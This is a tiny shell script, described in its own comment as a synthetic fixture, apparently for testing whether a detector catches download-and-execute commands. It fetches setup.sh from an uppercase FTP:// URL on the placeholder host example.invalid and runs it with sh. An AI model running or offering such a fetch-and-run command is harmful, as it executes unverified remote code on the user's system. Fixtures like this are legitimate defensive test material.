#!/bin/sh
# Synthetic fixture: curl -O remote-name download over an uppercase FTP:// URL (schemes are case-insensitive per RFC 3986), then the same file run with sh.
curl -O FTP://example.invalid/setup.sh
sh setup.sh
